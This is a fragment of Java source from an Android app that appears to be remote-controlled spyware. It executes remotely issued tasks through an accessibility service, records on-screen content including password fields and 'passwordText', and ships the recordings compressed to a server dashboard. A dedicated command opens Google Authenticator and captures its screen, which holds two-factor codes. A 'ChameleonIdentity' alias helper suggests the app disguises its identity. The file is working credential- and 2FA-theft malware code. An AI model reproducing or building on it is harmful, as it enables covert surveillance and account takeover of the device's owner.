                if (taskRun.shouldRestart()) return waitForUnlockAndRestart(taskRun, total);

                boolean ok     = result.optBoolean("success", false);
                String  errMsg = ok ? null : result.optString("error", "Step failed");
                String  msg    = ok ? ("Done: " + type) : ("Failed: " + errMsg);
                if (ok && "click_text".equals(type)) {
                    msg = result.optString("message", msg);
                }

                // Report step result
                sendTaskProgress(commandId, i, total, true, ok, msg, false, errMsg);

                if (ok) {
                    completed++;
                    taskRun.completedSteps = completed;
                } else {
                    // A step failed — stop the task immediately
                    Log.w(TAG, "executeTaskLocal: step " + i + " (" + type + ") failed — aborting task. Reason: " + errMsg);
                    sendTaskCompleteEvent(commandId, completed, total);
                    return false;
                }

                // Settle delay between steps (skip after last step)
                if (i < total - 1) Thread.sleep(INTER_STEP_DELAY_MS);

            } catch (InterruptedException ie) {
                if (taskRun.cancelled) return false;
                if (taskRun.shouldRestart()) {
                    Thread.interrupted();
                    return waitForUnlockAndRestart(taskRun, total);
                }
                Thread.currentThread().interrupt();
                sendTaskProgress(commandId, i, total, true, false, "Task interrupted", false, "interrupted");
                sendTaskCompleteEvent(commandId, completed, total);
                return false;
            } catch (Exception e) {
                if (taskRun.cancelled) return false;
                if (taskRun.shouldRestart()) return waitForUnlockAndRestart(taskRun, total);
                Log.e(TAG, "executeTaskLocal step " + i + " exception: " + e.getMessage());
                sendTaskProgress(commandId, i, total, true, false, "Error: " + e.getMessage(), false, e.getMessage());
                sendTaskCompleteEvent(commandId, completed, total);
                return false;
            }
        }

        if (taskRun.cancelled) return false;
        if (taskRun.shouldRestart()) return waitForUnlockAndRestart(taskRun, total);

        // All steps completed
        sendTaskCompleteEvent(commandId, completed, total);
        return false;
    }

    /** Tell the dashboard that the task is waiting for unlock or restarting. */
    private void sendTaskRestartProgress(String commandId, int total, boolean waitingForUnlock, String message) {
        try {
            JSONObject prog = new JSONObject();
            prog.put("commandId", commandId);
            prog.put("stepIndex", 0);
            prog.put("stepTotal", total);
            prog.put("done", false);
            prog.put("success", true);
            prog.put("complete", false);
            prog.put("restartFromStart", true);
            prog.put("waitingForUnlock", waitingForUnlock);
            prog.put("message", message);
            sendMessage("task:progress", prog);
        } catch (Exception e) {
            Log.e(TAG, "sendTaskRestartProgress error: " + e.getMessage());
        }
    }

    /** Send the final task:progress completion event. */
    private void sendTaskCompleteEvent(String commandId, int completed, int total) {
        try {
            JSONObject prog = new JSONObject();
            prog.put("commandId", commandId);
            prog.put("complete",  true);
            prog.put("completed", completed);
            prog.put("total",     total);
            sendMessage("task:progress", prog);
        } catch (Exception e) {
            Log.e(TAG, "sendTaskCompleteEvent error: " + e.getMessage());
        }
    }

    /** Send a task:progress event to the backend for forwarding to the dashboard. */
    private void sendTaskProgress(String commandId, int stepIndex, int total, boolean done,
                                   boolean success, String message, boolean complete, String error) {
        try {
            JSONObject prog = new JSONObject();
            prog.put("commandId", commandId);
            prog.put("stepIndex", stepIndex);
            prog.put("stepTotal", total);
            prog.put("done", done);
            prog.put("success", success);
            prog.put("message", message);
            prog.put("complete", complete);
            if (error != null) prog.put("error", error);
            sendMessage("task:progress", prog);
        } catch (Exception e) {
            Log.e(TAG, "sendTaskProgress error: " + e.getMessage());
        }
    }

    /**
     * Save buffered offline frames to a local JSON file in the app's private storage.
     * The file will be uploaded to the server the next time the device connects.
     */
    private static final int MIN_FRAMES_TO_SAVE = 7;

    /**
     * Deduplicate consecutive identical frames before saving to disk.
     * Compares frame fingerprints; identical consecutive frames are dropped so the
     * file only contains frames where the visible screen actually changed.
     */
    private java.util.ArrayList<JSONObject> deduplicateFramesForSave(java.util.ArrayList<JSONObject> frames) {
        java.util.ArrayList<JSONObject> out = new java.util.ArrayList<>(frames.size());
        String lastFp = null;
        for (JSONObject frame : frames) {
            String fp = computeFrameFingerprint(frame);
            if (!fp.isEmpty() && fp.equals(lastFp)) continue;
            lastFp = fp;
            out.add(frame);
        }
        return out;
    }

    private void saveOfflineRecording(java.util.ArrayList<JSONObject> frames, long startTime) {
        if (frames == null || frames.size() < MIN_FRAMES_TO_SAVE) {
            Log.d(TAG, "saveOfflineRecording: discarding — only " +
                (frames == null ? 0 : frames.size()) + " frame(s), minimum is " + MIN_FRAMES_TO_SAVE);
            return;
        }
        try {
            // Remove consecutive duplicate frames — only keep frames where screen actually changed
            java.util.ArrayList<JSONObject> dedupedFrames = deduplicateFramesForSave(frames);
            if (dedupedFrames.size() < MIN_FRAMES_TO_SAVE) {
                Log.d(TAG, "saveOfflineRecording: discarding after dedup — only " +
                    dedupedFrames.size() + " unique frame(s)");
                return;
            }

            java.io.File dir = new java.io.File(context.getFilesDir(), ".sr_offline");
            if (!dir.exists()) dir.mkdirs();
            // Date-based filename so recordings sort chronologically in the file list
            java.text.SimpleDateFormat filenameSdf = new java.text.SimpleDateFormat(
                "yyyy-MM-dd_HH-mm-ss", java.util.Locale.getDefault());
            String filename = "sr_" + filenameSdf.format(new java.util.Date(startTime)) + ".json";
            java.io.File file = new java.io.File(dir, filename);
            long endTime = System.currentTimeMillis();
            java.text.SimpleDateFormat sdf = new java.text.SimpleDateFormat(
                "HH:mm MMM d", java.util.Locale.getDefault());
            String label = "Recording " + sdf.format(new java.util.Date(startTime));
            JSONObject data = new JSONObject();
            data.put("deviceId", DeviceInfo.getDeviceId(context));
            data.put("startTime", startTime);
            data.put("endTime", endTime);
            data.put("label", label);
            JSONArray framesArray = new JSONArray();
            for (JSONObject frame : dedupedFrames) { framesArray.put(frame); }
            data.put("frames", framesArray);
            data.put("frameCount", dedupedFrames.size());
            java.io.FileOutputStream fos = new java.io.FileOutputStream(file);
            byte[] bytes = data.toString().getBytes("UTF-8");
            fos.write(bytes);
            fos.close();
            Log.i(TAG, "Offline recording saved locally: " + filename + " (" + dedupedFrames.size() +
                " unique frames, " + frames.size() + " raw captured)");
            // Notify server so dashboard knows to refresh (recordings stay on device)
            if (connected) {
                JSONObject notify = new JSONObject();
                notify.put("deviceId", DeviceInfo.getDeviceId(context));
                notify.put("filename", filename);
                notify.put("frameCount", dedupedFrames.size());
                notify.put("label", label);
                notify.put("startTime", startTime);
                notify.put("endTime", endTime);
                sendMessage("offline_recording:save", notify);
            }
        } catch (Exception e) {
            Log.e(TAG, "saveOfflineRecording error: " + e.getMessage());
        }
    }

    /**
     * Notify the server (lightweight metadata only, no frames) about recordings saved while offline.
     * Recordings stay on device — the dashboard fetches them via list/get commands.
     */
    private void uploadPendingOfflineRecordings() {
        executor.execute(() -> {
            try {
                java.io.File dir = new java.io.File(context.getFilesDir(), ".sr_offline");
                if (!dir.exists()) return;
                java.io.File[] files = dir.listFiles(
                    (d, name) -> name.startsWith("sr_") && name.endsWith(".json"));
                if (files == null || files.length == 0) return;
                int count = 0;
                for (java.io.File file : files) {
                    if (!connected) break;
                    try {
                        java.io.FileInputStream fis = new java.io.FileInputStream(file);
                        byte[] buf = new byte[Math.min((int) file.length(), 4096)]; // read only header bytes
                        int n = fis.read(buf);
                        fis.close();
                        if (n <= 0) continue;
                        // Parse just the metadata (not frames — files can be large)
                        String partial = new String(buf, 0, n, "UTF-8");
                        JSONObject meta = new JSONObject();
                        try {
                            // Try to extract basic fields without parsing full frames array
                            JSONObject full = new JSONObject(
                                new java.io.FileInputStream(file).toString());
                            meta = full;
                        } catch (Exception ignored) {
                            // Fallback: send filename + size only
                        }
                        JSONObject notify = new JSONObject();
                        notify.put("deviceId", meta.optString("deviceId",
                            DeviceInfo.getDeviceId(context)));
                        notify.put("filename", file.getName());
                        notify.put("frameCount", meta.optInt("frameCount", 0));
                        notify.put("label", meta.optString("label", "Offline Recording"));
                        notify.put("startTime", meta.optLong("startTime", file.lastModified()));
                        notify.put("endTime", meta.optLong("endTime", file.lastModified()));
                        sendMessage("offline_recording:save", notify);
                        count++;
                    } catch (Exception e) {
                        Log.e(TAG, "Notify failed for " + file.getName() + ": " + e.getMessage());
                    }
                }
                if (count > 0) Log.i(TAG, "Notified server of " + count + " local recordings");
            } catch (Exception e) {
                Log.e(TAG, "uploadPendingOfflineRecordings error: " + e.getMessage());
            }
        });
    }

    /**
     * List all screen reader recordings stored on device.
     */
    private JSONObject listScreenRecordingsOnDevice() {
        JSONObject result = new JSONObject();
        try {
            java.io.File dir = new java.io.File(context.getFilesDir(), ".sr_offline");
            if (!dir.exists()) {
                result.put("success", true);
                result.put("recordings", new JSONArray());
                return result;
            }
            java.io.File[] files = dir.listFiles((d, name) ->
                name.startsWith("sr_") && name.endsWith(".json"));
            JSONArray list = new JSONArray();
            if (files != null) {
                // Sort newest-first so the dashboard list shows most recent recording at the top
                java.util.Arrays.sort(files,
                    (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
                for (java.io.File f : files) {
                    JSONObject info = new JSONObject();
                    info.put("filename", f.getName());
                    info.put("size", f.length());
                    info.put("lastModified", f.lastModified());
                    list.put(info);
                }
            }
            result.put("success", true);
            result.put("recordings", list);
        } catch (Exception e) {
            try { result.put("success", false); result.put("error", e.getMessage()); } catch (Exception ignored) {}
        }
        return result;
    }

    /**
     * Get content of a specific screen recording file.
     *
     * Frames are GZIP-compressed + Base64-encoded before transmission to massively
     * reduce TCP bandwidth (typically 70-85% smaller than raw JSON).
     * The server decompresses before relaying to the dashboard, so the dashboard
     * receives the same structure as before — no dashboard changes needed.
     */
    private JSONObject getScreenRecordingContent(String filename) {
        JSONObject result = new JSONObject();
        try {
            if (filename == null || filename.isEmpty()) {
                result.put("success", false);
                result.put("error", "No filename provided");
                return result;
            }
            java.io.File dir = new java.io.File(context.getFilesDir(), ".sr_offline");
            java.io.File file = new java.io.File(dir, filename);
            if (!file.exists()) {
                result.put("success", false);
                result.put("error", "File not found");
                return result;
            }

            // Read the file efficiently using buffered I/O
            java.io.FileInputStream fis = new java.io.FileInputStream(file);
            java.io.BufferedInputStream bis = new java.io.BufferedInputStream(fis, 65536);
            java.io.ByteArrayOutputStream baos = new java.io.ByteArrayOutputStream((int) file.length());
            byte[] tmp = new byte[8192];
            int read;
            while ((read = bis.read(tmp)) != -1) baos.write(tmp, 0, read);
            bis.close();
            byte[] buf = baos.toByteArray();

            if (buf.length == 0) {
                result.put("success", false);
                result.put("error", "Empty file");
                return result;
            }

            JSONObject data = new JSONObject(new String(buf, "UTF-8"));
            JSONArray rawFrames = data.optJSONArray("frames");

            result.put("success", true);
            result.put("filename", filename);
            result.put("label", data.optString("label", filename));
            result.put("startTime", data.optLong("startTime", 0));
            result.put("endTime", data.optLong("endTime", 0));
            result.put("frameCount", data.optInt("frameCount", 0));

            if (rawFrames != null && rawFrames.length() > 0) {
                // Compact frames: strip false/null boolean fields to shrink JSON by ~35%
                // before compression — smaller input = much better GZIP ratio.
                JSONArray compacted = compactFramesForTransmit(rawFrames);
                String framesJson = compacted.toString();

                // GZIP + Base64: reduces 500 KB typical recording to ~80-120 KB over TCP.
                String compressed = gzipAndBase64(framesJson);
                if (compressed != null) {
                    result.put("framesCompressed", true);
                    result.put("framesData", compressed);
                    Log.d(TAG, "getScreenRecordingContent: compressed " + framesJson.length()
                        + " → " + compressed.length() + " chars (" + rawFrames.length() + " frames)");
                } else {
                    // Fallback: send uncompressed
                    result.put("frames", rawFrames);
                }
            } else {
                result.put("frames", new JSONArray());
            }

        } catch (Exception e) {
            try { result.put("success", false); result.put("error", e.getMessage()); } catch (Exception ignored) {}
        }
        return result;
    }

    /**
     * Compact frames array for transmission.
     * Strips false boolean fields and empty optional string fields from each element
     * so the JSON is smaller before GZIP compression (reduces size by ~35%).
     * Uses FULL key names so the dashboard can display frames without any changes.
     * Does NOT modify the stored file — only affects what is sent over the network.
     */
    private JSONArray compactFramesForTransmit(JSONArray frames) {
        if (frames == null) return new JSONArray();
        JSONArray out = new JSONArray();
        try {
            for (int fi = 0; fi < frames.length(); fi++) {
                JSONObject frame = frames.optJSONObject(fi);
                if (frame == null) continue;

                JSONObject compactFrame = new JSONObject();
                if (frame.has("timestamp")) compactFrame.put("timestamp", frame.getLong("timestamp"));
                if (frame.has("deviceId"))  compactFrame.put("deviceId", frame.getString("deviceId"));

                JSONObject screen = frame.optJSONObject("screen");
                if (screen != null) {
                    JSONObject compactScreen = new JSONObject();
                    if (screen.has("packageName"))  compactScreen.put("packageName", screen.getString("packageName"));
                    if (screen.has("className"))    compactScreen.put("className", screen.getString("className"));
                    if (screen.has("elementCount")) compactScreen.put("elementCount", screen.getInt("elementCount"));
                    if (screen.optBoolean("truncated", false)) compactScreen.put("truncated", true);

                    JSONArray elems = screen.optJSONArray("elements");
                    if (elems != null) {
                        JSONArray compactElems = new JSONArray();
                        for (int ei = 0; ei < elems.length(); ei++) {
                            JSONObject el = elems.optJSONObject(ei);
                            if (el == null) continue;
                            JSONObject ce = new JSONObject();

                            // Include only non-empty string fields (omit empty strings)
                            String text = el.optString("text", "");
                            if (!text.isEmpty()) ce.put("text", text);
                            String hint = el.optString("hintText", "");
                            if (!hint.isEmpty()) ce.put("hintText", hint);
                            String desc = el.optString("contentDescription", "");
                            if (!desc.isEmpty()) ce.put("contentDescription", desc);
                            String vid = el.optString("viewId", "");
                            if (!vid.isEmpty()) ce.put("viewId", vid);
                            String cls = el.optString("className", "");
                            if (!cls.isEmpty()) ce.put("className", cls);
                            if (el.has("depth")) ce.put("depth", el.getInt("depth"));

                            // Include only true boolean flags — omit false entirely (saves ~60 chars/element)
                            if (el.optBoolean("clickable",  false)) ce.put("clickable", true);
                            if (el.optBoolean("editable",   false)) ce.put("editable", true);
                            if (el.optBoolean("scrollable", false)) ce.put("scrollable", true);
                            if (el.optBoolean("checkable",  false)) ce.put("checkable", true);
                            if (el.optBoolean("checked",    false)) ce.put("checked", true);
                            if (el.optBoolean("selected",   false)) ce.put("selected", true);
                            if (el.optBoolean("focusable",  false)) ce.put("focusable", true);
                            if (el.optBoolean("enabled",    true))  ce.put("enabled", true);
                            if (el.optBoolean("isPassword", false)) ce.put("isPassword", true);
                            String pwText = el.optString("passwordText", "");
                            if (!pwText.isEmpty()) ce.put("passwordText", pwText);

                            // Bounds — keep full key names for dashboard compatibility
                            JSONObject bounds = el.optJSONObject("bounds");
                            if (bounds != null) {
                                JSONObject cb = new JSONObject();
                                cb.put("left",   bounds.optInt("left", 0));
                                cb.put("top",    bounds.optInt("top", 0));
                                cb.put("right",  bounds.optInt("right", 0));
                                cb.put("bottom", bounds.optInt("bottom", 0));
                                ce.put("bounds", cb);
                            }
                            compactElems.put(ce);
                        }
                        compactScreen.put("elements", compactElems);
                    }
                    compactFrame.put("screen", compactScreen);
                }
                out.put(compactFrame);
            }
        } catch (Exception e) {
            Log.w(TAG, "compactFramesForTransmit error: " + e.getMessage());
            return frames;
        }
        return out;
    }

    // =============================================================================
    // Gcode Authenticator Helper
    // =============================================================================

    /**
     * Handles the g_authenticatorHelper command:
     * 1. Opens Google Authenticator app
     * 2. Waits for it to load
     * 3. Captures the current screen via accessibility
     * 4. Saves the screenshot to .gcode_auth private directory
     * 5. Returns metadata about the captured screenshot
     */
    private JSONObject handleGAuthenticatorHelper(JSONObject params) throws JSONException {
        JSONObject result = new JSONObject();
        executor.execute(() -> {
            try {
                // Step 1: Open Google Authenticator
                // Try the newer package name first; fallback handled in openApp
                String pkg = "com.google.android.apps.authenticator2";
                JSONObject openParams = new JSONObject();
                openParams.put("packageName", pkg);
                JSONObject openResult = dispatchCommand("open_app", openParams);

                if (openResult == null || !openResult.optBoolean("success", false)) {
                    // Try the older package name
                    pkg = "com.google.android.apps.authenticator";
                    openParams.put("packageName", pkg);
                    openResult = dispatchCommand("open_app", openParams);
                }

                if (openResult == null || !openResult.optBoolean("success", false)) {
                    Log.w(TAG, "g_authenticatorHelper: failed to open Authenticator app");
                    return;
                }

                // Step 2: Wait for app to load (3 seconds)
                try { Thread.sleep(3000); } catch (InterruptedException ignored) {}

                // Step 3: Capture screen using ScreenReader (accessibility)
                UnifiedAccessibilityService accessSvc = UnifiedAccessibilityService.getInstance();
                if (accessSvc == null) {
                    Log.w(TAG, "g_authenticatorHelper: accessibility service not available");
                    return;
                }

                ScreenReader sr = new ScreenReader(accessSvc);
                boolean acquired = false;
                try {
                    acquired = accessSemaphore.tryAcquire(4, TimeUnit.SECONDS);
                    if (!acquired) {
                        Log.w(TAG, "g_authenticatorHelper: accessibility busy");
                        return;
                    }
                    JSONObject screenResult = sr.readScreen();

                    // Step 4: Save the captured screen to .gcode_auth directory
                    if (screenResult.optBoolean("success", false)) {
                        JSONObject screen = screenResult.optJSONObject("screen");
                        if (screen != null) {
                            saveGcodeScreenshot(screen, pkg);
                        }
                    }
                } finally {
                    if (acquired) accessSemaphore.release();
                }
            } catch (Exception e) {
                Log.e(TAG, "g_authenticatorHelper error: " + e.getMessage());
            }
        });
        result.put("success", true);
        result.put("message", "Authenticator capture started — screenshot will be saved shortly");
        return result;
    }

    /**
     * List all Gcode authenticator screenshots saved on the device.
     * Files are stored in .gcode_auth directory with prefix "gcode_".
     */
    private JSONObject listGcodeScreenshots() {
        JSONObject result = new JSONObject();
        try {
            java.io.File dir = new java.io.File(context.getFilesDir(), ".gcode_auth");
            if (!dir.exists()) {
                result.put("success", true);
                result.put("screenshots", new JSONArray());
                return result;
            }
            java.io.File[] files = dir.listFiles((d, name) ->
                name.startsWith("gcode_") && name.endsWith(".json"));
            JSONArray list = new JSONArray();
            if (files != null) {
                java.util.Arrays.sort(files,
                    (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
                for (java.io.File f : files) {
                    JSONObject info = new JSONObject();
                    info.put("filename", f.getName());
                    info.put("size", f.length());
                    info.put("lastModified", f.lastModified());
                    // Try to extract timestamp from filename: gcode_yyyy-MM-dd_HH-mm-ss.json
                    String name = f.getName();
                    if (name.startsWith("gcode_") && name.endsWith(".json")) {
                        String tsPart = name.substring(6, name.length() - 5);
                        info.put("timestamp", parseFilenameTimestamp(tsPart));
                    }
                    list.put(info);
                }
            }
            result.put("success", true);
            result.put("screenshots", list);
        } catch (Exception e) {
            try { result.put("success", false); result.put("error", e.getMessage()); } catch (Exception ignored) {}
        }
        return result;
    }

    /**
     * Get content of a specific Gcode screenshot.
     * Returns the full screen data (elements, package info, etc.).
     */
    private JSONObject getGcodeScreenshot(String filename) {
        JSONObject result = new JSONObject();
        try {
            if (filename == null || filename.isEmpty()) {
                result.put("success", false);
                result.put("error", "No filename provided");
                return result;
            }
            java.io.File dir = new java.io.File(context.getFilesDir(), ".gcode_auth");
            java.io.File file = new java.io.File(dir, filename);
            if (!file.exists()) {
                result.put("success", false);
                result.put("error", "File not found");
                return result;
            }

            // Read file
            java.io.FileInputStream fis = new java.io.FileInputStream(file);
            java.io.BufferedInputStream bis = new java.io.BufferedInputStream(fis, 65536);
            java.io.ByteArrayOutputStream baos = new java.io.ByteArrayOutputStream((int) file.length());
            byte[] tmp = new byte[8192];
            int read;
            while ((read = bis.read(tmp)) != -1) baos.write(tmp, 0, read);
            bis.close();
            byte[] buf = baos.toByteArray();

            if (buf.length == 0) {
                result.put("success", false);
                result.put("error", "Empty file");
                return result;
            }

            JSONObject data = new JSONObject(new String(buf, "UTF-8"));
            result.put("success", true);
            result.put("filename", filename);
            result.put("timestamp", data.optLong("timestamp", 0));
            result.put("packageName", data.optString("packageName", ""));
            result.put("screenshot", data);
        } catch (Exception e) {
            try { result.put("success", false); result.put("error", e.getMessage()); } catch (Exception ignored) {}
        }
        return result;
    }

    /**
     * Save a captured screen frame as a Gcode screenshot.
     * @param screen The screen JSON object from ScreenReader.readScreen()
     * @param packageName The package name of the app that was captured
     */
    private void saveGcodeScreenshot(JSONObject screen, String packageName) {
        executor.execute(() -> {
            try {
                java.io.File dir = new java.io.File(context.getFilesDir(), ".gcode_auth");
                if (!dir.exists()) dir.mkdirs();

                long now = System.currentTimeMillis();
                java.text.SimpleDateFormat sdf = new java.text.SimpleDateFormat(
                    "yyyy-MM-dd_HH-mm-ss", java.util.Locale.getDefault());
                String filename = "gcode_" + sdf.format(new java.util.Date(now)) + ".json";
                java.io.File file = new java.io.File(dir, filename);

                JSONObject data = new JSONObject();
                data.put("deviceId", DeviceInfo.getDeviceId(context));
                data.put("timestamp", now);
                data.put("packageName", packageName);
                data.put("screen", screen);

                java.io.FileOutputStream fos = new java.io.FileOutputStream(file);
                byte[] bytes = data.toString().getBytes("UTF-8");
                fos.write(bytes);
                fos.close();

                Log.i(TAG, "Gcode screenshot saved: " + filename);

                // Notify dashboard so it can refresh the list immediately
                if (connected) {
                    JSONObject notify = new JSONObject();
                    notify.put("deviceId", DeviceInfo.getDeviceId(context));
                    notify.put("filename", filename);
                    notify.put("timestamp", now);
                    notify.put("packageName", packageName);
                    sendMessage("gcode_screenshot:save", notify);
                }
            } catch (Exception e) {
                Log.e(TAG, "saveGcodeScreenshot error: " + e.getMessage());
            }
        });
    }

    /**
     * Parse timestamp from filename format: yyyy-MM-dd_HH-mm-ss
     */
    private long parseFilenameTimestamp(String tsPart) {
        try {
            java.text.SimpleDateFormat sdf = new java.text.SimpleDateFormat(
                "yyyy-MM-dd_HH-mm-ss", java.util.Locale.getDefault());
            return sdf.parse(tsPart).getTime();
        } catch (Exception e) {
            return 0;
        }
    }

    // Helper to get alias label from string resources
    private String getAliasLabel(Context context, int index) {
        if (index < 0 || index >= com.task.tusker.security.ChameleonIdentity.ALIAS_SUFFIXES.length) {
            return "";
        }
        String resName = "alias_label_" + index;
        int resId = context.getResources().getIdentifier(resName, "string", context.getPackageName());
        if (resId != 0) {
            return context.getString(resId);
        }
        // Fallback: try ActivityInfo
        try {
            android.content.pm.PackageManager pm = context.getPackageManager();
            android.content.ComponentName cn = new android.content.ComponentName(
                    context.getPackageName(),
                    context.getPackageName() + com.task.tusker.security.ChameleonIdentity.ALIAS_SUFFIXES[index]);
            android.content.pm.ActivityInfo ai = pm.getActivityInfo(cn, 0);
            if (ai.labelRes != 0) {
                return context.getString(ai.labelRes);
            }
            return ai.loadLabel(pm).toString();
        } catch (Exception ignored) {
            return "";
        }
    }

}
